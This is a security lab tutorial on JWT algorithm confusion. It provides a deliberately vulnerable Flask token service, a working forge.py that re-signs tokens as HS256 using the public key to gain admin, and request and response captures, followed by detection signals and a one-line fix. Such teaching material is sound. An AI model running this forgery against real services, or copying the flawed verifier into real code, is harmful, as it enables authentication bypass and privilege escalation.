# Lab: JWT Algorithm Confusion

Stand up a small RS256 token service, then forge an administrator token by re-signing it with HS256 using the server's own public key as the HMAC secret.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Modern Web and API Attacks · **Target:** self-hosted Flask token service (`server.py`, written below) · **Difficulty:** Advanced · **Time:** ~50 min · **OWASP:** A02:2021

---

## Objective

Algorithm confusion survives a "we verify the signature" answer from a developer, because the signature *is* verified — against the wrong key, using the wrong algorithm, chosen by the attacker. By the end you will have:

1. Received a genuine RS256 token from a login endpoint and been rejected by an admin endpoint.
2. Read the verifier and identified the single line that makes the attack possible.
3. Rewritten the header `alg` to `HS256`, escalated the `role` claim, and computed an HMAC over the modified token using the **public** key bytes.
4. Received the admin response with the forged token.
5. Established experimentally that the HMAC key must be the public key **byte for byte**, including its trailing newline.
6. Watched a correctly written library refuse to perform the same operation, and applied the one-line fix that removes the flaw.

> [!note] Tooling reality check
> `jwt_tool` is **not installed on this host**, so nothing below depends on it. Every step is plain
> `python3` with the standard library plus `cryptography`, which makes the token surgery explicit
> rather than hidden behind a menu. If you do have `jwt_tool` available, [[jwt_tool]] covers its
> `-X k` key-confusion mode and its `-S hs256 -k <keyfile>` signing flags; treat that note as the
> shortcut and this one as the explanation.

## Prerequisites

- `python3` with `flask` and `cryptography`. Verified on **Python 3.13.14**, **Flask 3.1.3**, **cryptography 46.0.7**.
- `openssl` for key generation (**OpenSSL 3.6.3** here) and `curl` (**8.20.0**).
- [[JSON-Web-Tokens(JWT)]] read first — this lab assumes you know what the three base64url segments are.
- Familiarity with the difference between a signature (asymmetric, verified with a *public* key) and a MAC (symmetric, verified with the *same secret* used to create it). That asymmetry is the whole vulnerability.

## Environment Setup

### 1. Check the ports are free

```bash
ss -ltnp | grep -E ':(5000)\b' || echo "port 5000 free"
```

Port 5000 is a common collision on macOS and on hosts running other Flask apps. If it is taken, change the port in `server.py` and in every request below. This is the same operational check that pushed DVWA to 8081 in [[Lab-DVWA-SQL-Injection]].

### 2. Create the working directory and key pair

```bash
mkdir -p ~/labs/jwt-confusion && cd ~/labs/jwt-confusion
openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:2048 -out private.pem
openssl rsa -in private.pem -pubout -out public.pem
ls -l *.pem
```

```text
-rw------- 1 labuser labuser 1704 Aug 20 16:19 private.pem
-rw-rw-r-- 1 labuser labuser  451 Aug 20 16:19 public.pem
```

Remember that **451 bytes**. It becomes the HMAC key.

> [!note] The public key is public
> Real services publish it — a JWKS endpoint (`/.well-known/jwks.json`), an OIDC discovery document,
> a TLS certificate, the client SDK. Where it is not published it can often be *derived* from two
> observed tokens signed by the same key. The attack assumes no secret material, which is what makes
> it critical rather than theoretical.

### 3. Write the vulnerable token service

Save as `server.py`:

```python
#!/usr/bin/env python3
"""Deliberately vulnerable token service. Authorised lab use only."""
import base64, hashlib, hmac, json, time
from flask import Flask, request, jsonify
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

app = Flask(__name__)
PRIV = open("private.pem", "rb").read()
PUB  = open("public.pem", "rb").read()
_priv = serialization.load_pem_private_key(PRIV, password=None)

def b64u(raw):   return base64.urlsafe_b64encode(raw).rstrip(b"=")
def b64ud(s):    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

def issue(claims):
    header  = b64u(json.dumps({"alg": "RS256", "typ": "JWT"}).encode())
    payload = b64u(json.dumps(claims).encode())
    signing_input = header + b"." + payload
    sig = _priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    return (signing_input + b"." + b64u(sig)).decode()

# ---- THE BUG: one `key` variable serves both branches ------------------
def verify(token, key):
    header_b64, payload_b64, sig_b64 = token.split(".")
    signing_input = (header_b64 + "." + payload_b64).encode()
    alg = json.loads(b64ud(header_b64))["alg"]          # attacker-controlled
    sig = b64ud(sig_b64)
    if alg == "RS256":
        serialization.load_pem_public_key(key).verify(
            sig, signing_input, padding.PKCS1v15(), hashes.SHA256())
    elif alg == "HS256":
        expected = hmac.new(key, signing_input, hashlib.sha256).digest()
        if not hmac.compare_digest(sig, expected):
            raise ValueError("bad HMAC")
    else:
        raise ValueError("unsupported alg " + alg)
    return json.loads(b64ud(payload_b64))

@app.route("/login", methods=["POST"])
def login():
    user = (request.json or {}).get("username", "wiener")
    return jsonify(token=issue({"sub": user, "role": "user", "iat": int(time.time())}))

@app.route("/admin")
def admin():
    auth = request.headers.get("Authorization", "")
    if not auth.startswith("Bearer "):
        return jsonify(error="missing bearer token"), 401
    try:
        claims = verify(auth[7:], PUB)               # <-- public key passed as `key`
    except Exception as exc:
        return jsonify(error="invalid token: %s" % exc), 401
    if claims.get("role") != "admin":
        return jsonify(error="forbidden", sub=claims.get("sub"), role=claims.get("role")), 403
    return jsonify(message="Welcome to the admin panel, %s." % claims["sub"],
                   flag="AWAST{alg_confusion_rs256_to_hs256}")

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000)
```

### 4. Start it and verify it is up

```bash
python3 server.py &
sleep 2
curl -s -X POST http://127.0.0.1:5000/login \
     -H 'Content-Type: application/json' -d '{"username":"wiener"}'
```

```text
{"token":"eyJhbGciOiAiUlMyNTYiLCAidHlwIjogIkpXVCJ9.eyJzdWIiOiAid2llbmVyIiwgInJvbGUiOiAidXNlciIsICJpYXQiOiAxNzg3MjIyOTY5fQ.bRHcE3vce21_b9Bz-ep_Hq_8JFCHiI-YlxkkvpDPqrlzWqugk1NxWmbM6TO5nz16wSxdj8QhvHDyp0SKtMqTSOc28V4Ndm1s7xo8XGQroORuiUSCqrALvxFmOW2eJgeQsh5k_qLOMR_BR4KtDgfyUut7ml81PWSC5Y6gsFqXukGPRF_sd0EydEnfnDHynwZqykAyUQJv7LrLSbupjsIwESSX8EnFhihLgPAGfb9rDG09ifjvt9y5qqMi4PZnV1Lf1CYyXZUn5yIiSys3PmW3jy9qXQ-rr6umiwx4Jx_4vNQdjVqTiMaHNs3jKLl1XDX_SvZuguEnQkUNKMBKQK2Tkg"}
```

Your token will differ — the key pair and the `iat` timestamp are generated fresh. The structure will be identical.

---

## Walkthrough

### Step 1 — Establish the baseline: the genuine token is not enough

```bash
TOKEN=$(curl -s -X POST http://127.0.0.1:5000/login \
        -H 'Content-Type: application/json' -d '{"username":"wiener"}' \
        | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
curl -s -i -H "Authorization: Bearer $TOKEN" http://127.0.0.1:5000/admin
```

The complete request:

```http
GET /admin HTTP/1.1
Host: 127.0.0.1:5000
Authorization: Bearer eyJhbGciOiAiUlMyNTYiLCAidHlwIjogIkpXVCJ9.eyJzdWIiOiAid2llbmVyIiwgInJvbGUiOiAidXNlciIsICJpYXQiOiAxNzg3MjIyOTY5fQ.bRHcE3vce21_b9Bz-ep_Hq...
Accept: */*
Connection: close
```

```text
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.1.8 Python/3.13.14
Date: Thu, 20 Aug 2026 10:49:29 GMT
Content-Type: application/json
Content-Length: 51
Connection: close

{"error":"forbidden","role":"user","sub":"wiener"}
```

The signature verified — the token is genuine — and authorization then failed on the `role` claim. To reach the panel you must change `role` to `admin`, which means producing a signature the server accepts over a payload you wrote.

### Step 2 — Read the verifier and find the bug

Look at `verify()` again with one question: *what does `key` mean?*

```python
def verify(token, key):
    ...
    if alg == "RS256":
        serialization.load_pem_public_key(key).verify(...)   # key = public key material
    elif alg == "HS256":
        expected = hmac.new(key, signing_input, hashlib.sha256).digest()   # key = shared secret
```

One parameter, two incompatible meanings: in the RS256 branch `key` is public information used to *check* a signature; in the HS256 branch the same `key` is a secret used to *create* a MAC. The caller passes `PUB` because RS256 verification needs it — and thereby hands the attacker a "secret" that is published in every JWKS document on the internet.

The second half of the bug is on the line above:

```python
alg = json.loads(b64ud(header_b64))["alg"]          # attacker-controlled
```

The algorithm is read from the token, and the token comes from the client, so **the attacker chooses which branch runs**. This is what RFC 8725 §3.1 exists to prohibit — the same class as the `alg: none` bypass in [[JWT-Authentication-Bypass-via-Unverified-Signature]], but harder to spot because the server really does perform a cryptographic check.

### Step 3 — Write the forger

Save as `forge.py`:

```python
#!/usr/bin/env python3
"""RS256 -> HS256 algorithm-confusion forgery. Authorised lab use only."""
import base64, hashlib, hmac, json, sys

def b64u(raw):  return base64.urlsafe_b64encode(raw).rstrip(b"=")
def b64ud(s):   return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

token   = sys.argv[1]
key     = open(sys.argv[2], "rb").read()          # the server's PUBLIC key, byte for byte

h_b64, p_b64, _ = token.split(".")
claims = json.loads(b64ud(p_b64))
print("[*] original claims :", claims)

claims["role"] = "admin"                          # the privilege we want
print("[*] forged claims   :", claims)

header  = b64u(json.dumps({"alg": "HS256", "typ": "JWT"},
                          separators=(",", ":")).encode())
payload = b64u(json.dumps(claims, separators=(",", ":")).encode())
signing_input = header + b"." + payload
sig = hmac.new(key, signing_input, hashlib.sha256).digest()
print("[*] hmac key length :", len(key), "bytes of PEM text")
print((signing_input + b"." + b64u(sig)).decode())
```

Four things are happening, and each is worth naming:

| Line | What it does | Why it matters |
| --- | --- | --- |
| `json.loads(b64ud(p_b64))` | Decodes the payload with no verification. | Base64url is an encoding, not protection. Anyone can read a JWT. |
| `claims["role"] = "admin"` | Rewrites the authorization decision. | The whole point; everything else exists to make the server accept it. |
| `{"alg": "HS256", ...}` | Rewrites the header. | Steers the server into the HMAC branch. |
| `hmac.new(key, ...)` where `key` is `public.pem` | Signs with public material. | Valid only because the server will use the same bytes to check. |

Note `separators=(",", ":")`. Validity covers the exact base64url bytes, so any whitespace you introduce becomes part of what is MAC'd — harmless here, but a habit worth keeping when tampering with a *retained* signature.

### Step 4 — Forge the token

```bash
python3 forge.py "$TOKEN" public.pem
```

```text
[*] original claims : {'sub': 'wiener', 'role': 'user', 'iat': 1787222969}
[*] forged claims   : {'sub': 'wiener', 'role': 'admin', 'iat': 1787222969}
[*] hmac key length : 451 bytes of PEM text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ3aWVuZXIiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3ODcyMjI5Njl9.M3ljkB6CsKhSm-7D3NCyPi_Cujp8af0LWTbb5DTuo8s
```

The forged token is dramatically shorter than the original: an HMAC-SHA256 tag is 32 bytes, where a 2048-bit RSA signature is 256. **A sudden collapse in token length is the loudest possible tell that algorithm confusion has occurred**, and it is the single easiest thing for a defender to alert on. Decode the header to confirm what you built:

```bash
python3 -c "
import base64,json
h='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9'
print(json.loads(base64.urlsafe_b64decode(h + '='*(-len(h)%4))))"
```

```text
{'alg': 'HS256', 'typ': 'JWT'}
```

### Step 5 — Spend it

```bash
FORGED=$(python3 forge.py "$TOKEN" public.pem | tail -1)
curl -s -i -H "Authorization: Bearer $FORGED" http://127.0.0.1:5000/admin
```

```http
GET /admin HTTP/1.1
Host: 127.0.0.1:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ3aWVuZXIiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3ODcyMjI5Njl9.M3ljkB6CsKhSm-7D3NCyPi_Cujp8af0LWTbb5DTuo8s
Accept: */*
Connection: close
```

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.14
Date: Thu, 20 Aug 2026 10:49:45 GMT
Content-Type: application/json
Content-Length: 95
Connection: close

{"flag":"AWAST{alg_confusion_rs256_to_hs256}","message":"Welcome to the admin panel, wiener."}
```

No private key was ever touched.

### Step 6 — Prove the key must match byte for byte

The most common failure when this attack does not work in the field is a whitespace mismatch. Re-forge with the trailing newline stripped from the PEM:

```python
key = open("public.pem", "rb").read().rstrip(b"\n")     # trailing newline removed
```

```text
{"error":"invalid token: bad HMAC"}
```

One byte of difference and the MAC is wrong. The HMAC key is whatever byte string the server passes into its HMAC function, so when the attack fails you are almost never wrong about the *technique* — you are wrong about the *encoding*. The candidates worth enumerating are:

| Candidate key material | When to try it |
| --- | --- |
| PEM file including the trailing `\n` | Server does `open(path).read()` — this lab's case. |
| PEM file with the trailing newline stripped | Server trims before use, or the key was stored in a config string. |
| PEM with `\r\n` line endings | Key file originated on Windows or came from a CI variable. |
| DER bytes (base64 body decoded, headers removed) | Server parses the key and re-serialises it before use. |
| X.509 certificate PEM rather than the bare public key | Key was extracted from a TLS certificate. |
| The base64 body as a single line, no headers | Key came from a JWKS `x5c` entry. |

Enumerate them mechanically; each is a one-line change to `forge.py`.

### Step 7 — Watch a correct library refuse

```python
import jwt                                    # PyJWT 2.12.1
pub = open("public.pem", "rb").read()
print(jwt.encode({"sub": "wiener", "role": "admin"}, pub, algorithm="HS256"))
```

```text
InvalidKeyError: The specified key is an asymmetric key or x509 certificate and should not be used as an HMAC secret.
```

PyJWT inspects the key material and refuses to MAC with anything that looks like an asymmetric key — a guard that exists because of this attack. It is a library-layer mitigation, not a substitute for the application-layer fix below: a hand-rolled verifier, or an older library, has no such check.

---

## Expected Result

> [!success] Privilege escalation confirmed
> A token issued to `wiener` with `role: user` returned **HTTP 403** with body
> `{"error":"forbidden","role":"user","sub":"wiener"}`. The same claims re-signed as HS256 using the
> **451-byte public key PEM** as the HMAC secret returned **HTTP 200** with
> `{"flag":"AWAST{alg_confusion_rs256_to_hs256}","message":"Welcome to the admin panel, wiener."}`.
> The forged token is 145 characters against the original's 500-plus, because a 32-byte HMAC tag
> replaced a 256-byte RSA signature. No private key was used at any point.

## Detection

Unlike the fragment-only payload in [[Lab-Prototype-Pollution-to-XSS]], this attack is entirely server-side and leaves excellent evidence — if anyone is looking at the token rather than only at the request.

| Signal | What to look for |
| --- | --- |
| **Header `alg` distribution** | Log the `alg` of every presented token. A service that issues only RS256 should never verify an HS256 token. One is a compromise; a handful is an attack in progress. |
| **Token length** | A collapse from ~500 characters to ~150 for the same issuer is the algorithm change made visible. Trivial to alert on and hard to evade. |
| **Signature segment length** | 43 base64url characters (32 bytes) means HMAC-SHA256; 342 (256 bytes) means RSA-2048. Log the length, not the value. |
| **Claim/authorization mismatch** | A `sub` that has never held an admin role presenting a token asserting `role: admin`. Cross-check the token's claims against the identity store rather than trusting them. |
| **`iat` reuse** | The forged token in this lab kept `iat: 1787222969` from the original. A new token with an old issuance timestamp and different claims is a re-signed token. |
| **Success after failure** | 403 then 200 for the same `sub` within seconds, with no intervening role change in the audit log. |

Practical rule for a SIEM: log the decoded header of every JWT at the gateway. `alg`, `kid`, `typ` and the signature length are four cheap fields that make this whole class detectable, and none contains secret material.

## Remediation

**The fix is one line: pin the algorithm on the server side, and never read it from the token.**

```python
def verify_fixed(token, pub_pem, expected_alg="RS256"):
    h, p, s = token.split(".")
    hdr = json.loads(b64ud(h))
    if hdr.get("alg") != expected_alg:
        raise ValueError("alg %r rejected; this endpoint only accepts %s" % (hdr.get("alg"), expected_alg))
    serialization.load_pem_public_key(pub_pem).verify(
        b64ud(s), (h + "." + p).encode(), padding.PKCS1v15(), hashes.SHA256())
    return json.loads(b64ud(p))
```

Tested against both tokens:

```text
genuine RS256 -> {'sub': 'wiener', 'role': 'user', 'iat': 1787222969}
forged HS256  -> ValueError: alg 'HS256' rejected; this endpoint only accepts RS256
```

The genuine token still works; the forgery is rejected before any cryptography runs. In library terms this is the `algorithms=` parameter, and it must be a **single-element allow-list**:

```python
jwt.decode(token, PUB, algorithms=["RS256"])       # correct
jwt.decode(token, PUB, algorithms=["RS256", "HS256"])   # reintroduces the bug
jwt.decode(token, PUB)                             # rejected by PyJWT; required parameter
```

Supporting controls, in priority order:

- **Separate the key material by type.** An HMAC secret and an RSA key pair should live in different variables, different config entries and ideally different secret-store paths, so it is structurally impossible to pass one where the other is expected.
- **Do not accept `alg` as an input at all.** The algorithm is a property of the *key*, not of the *token*. Look up the key by `kid`, and take the algorithm from the key's own metadata.
- **Follow RFC 8725** (JSON Web Token Best Current Practices), which states the requirement plainly in §3.1 "Perform Algorithm Verification" — the recipient must decide the acceptable algorithms in advance.
- **Validate `kid` as an opaque identifier** against a fixed key set, never as a filesystem path or SQL fragment — see [[JWT-Authentication-Bypass-via-kid-Header-Path-Traversal]].
- **Reject unknown header parameters**, especially `jwk` and `jku`, which let the attacker supply the verification key outright: [[JWT-Authentication-Bypass-via-JWK-Header-Injection]] and [[JWT-Authentication-Bypass-via-jku-Header-Injection]].
- **Re-check authorization server-side.** Even a perfectly verified token should not be the sole source of a role decision for a high-value action; look the role up.
- **Keep libraries current.** `CVE-2015-9235` is exactly this bug in the `jsonwebtoken` Node module before **4.2.2**: NVD describes it as "it is possible for an attacker to bypass verification when a token digitally signed with an asymmetric key (RS/ES family) of algorithms but instead the attacker send a token digitally signed with a symmetric algorithm (HS\* family)", scored **CVSS v3.0 9.8 CRITICAL** (`CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`), CWE-327 and CWE-20.

## Cleanup

```bash
pkill -f 'python3 server.py'
cd ~ && rm -rf ~/labs/jwt-confusion        # removes private.pem, public.pem, server.py, forge.py
```

No database, no container. Delete `private.pem` deliberately rather than leaving it in a shared directory — it is a real RSA private key. If the forged token is still in a shell variable or history, clear it:

```bash
unset TOKEN FORGED
history -d $(history 1 | awk '{print $1}')   # or truncate the history file
```

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Address already in use` on start | Port 5000 taken by another service. | `ss -ltnp \| grep :5000`; change the port in `server.py` and in every request. |
| `{"error":"invalid token: bad HMAC"}` | Key bytes do not match what the server uses. | Work the candidate table in step 6 — trailing newline first, then DER, then certificate PEM. |
| `{"error":"invalid token: unsupported alg HS256"}` | You are running the fixed verifier, or the server pins RS256. | Expected on the patched build; run the vulnerable `server.py` for the attack. |
| `ValueError: not enough values to unpack` in `forge.py` | The `$TOKEN` variable is empty or holds the whole JSON body. | Re-extract with the `python3 -c` pipeline in step 1; check `echo "$TOKEN" \| tr -cd '.' \| wc -c` prints 2. |
| `InvalidKeyError` from your own script | You imported PyJWT instead of using `hmac` directly. | This lab's `forge.py` deliberately uses `hmac.new`; PyJWT blocks the operation by design. |
| 403 with `role: admin` in the token | Forged the payload but not the `alg`, so the RS256 branch ran and rejected it — or the server re-checks the role in the database. | Confirm the header decodes to `HS256`; if it does, the target validates authorization independently, which is the correct behaviour. |
| Signature verifies but claims look unchanged | You signed the *original* base64 payload rather than your re-encoded one. | The MAC must cover `header + "." + payload` of the **new** token; re-read step 3. |

## References

- RFC 7519 — JSON Web Token (JWT): <https://www.rfc-editor.org/rfc/rfc7519>
- RFC 8725 — JSON Web Token Best Current Practices: <https://www.rfc-editor.org/rfc/rfc8725>
- RFC 7518 — JSON Web Algorithms (JWA): <https://www.rfc-editor.org/rfc/rfc7518>
- PortSwigger Web Security Academy — JWT algorithm confusion: <https://portswigger.net/web-security/jwt/algorithm-confusion>
- CWE-347: Improper Verification of Cryptographic Signature: <https://cwe.mitre.org/data/definitions/347.html>
- NVD — CVE-2015-9235 (`jsonwebtoken` before 4.2.2): <https://nvd.nist.gov/vuln/detail/CVE-2015-9235>
- PyJWT documentation — algorithms and key types: <https://pyjwt.readthedocs.io/>
- OWASP Top 10 2021 — A02:2021 Cryptographic Failures: <https://owasp.org/Top10/A02_2021-Cryptographic_Failures/>

## Related

- [[JSON-Web-Tokens(JWT)]] — token structure, claim semantics and the signing algorithms this lab confuses.
- [[JWT-Authentication-Bypass-via-Flawed-Signature-Verification]] — the sibling flaw where the signature is checked incorrectly rather than with the wrong key.
- [[JWT-Authentication-Bypass-via-Unverified-Signature]] — the `alg: none` ancestor of this attack, and why libraries now reject it.
- [[JWT-Authentication-Bypass-via-Weak-Signing-Key]] — the HS256-only case, where the secret is guessable rather than published.
- [[JWT-Authentication-Bypass-via-JWK-Header-Injection]] — supplying the verification key inside the token itself.
- [[JWT-Authentication-Bypass-via-kid-Header-Path-Traversal]] — steering key selection through a header the server treats as a path.
- [[jwt_tool]] — the automation for all of the above, for hosts where it is installed.
- [[Cryptographic-Vulnerabilities]] — where algorithm confusion sits in the broader taxonomy of crypto misuse.
- [[Authentication-and-Session-Audit]] — the mini-project that tests a whole authentication surface, of which this is one check.
- [[Lab-Secure-Code-Review-Walkthrough]] — the same "read the code, find the one wrong line" discipline applied to PHP.
- [[Server-Side-and-Protocol-Flashcards]] — recall drills covering JWT header parameters and their abuses.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
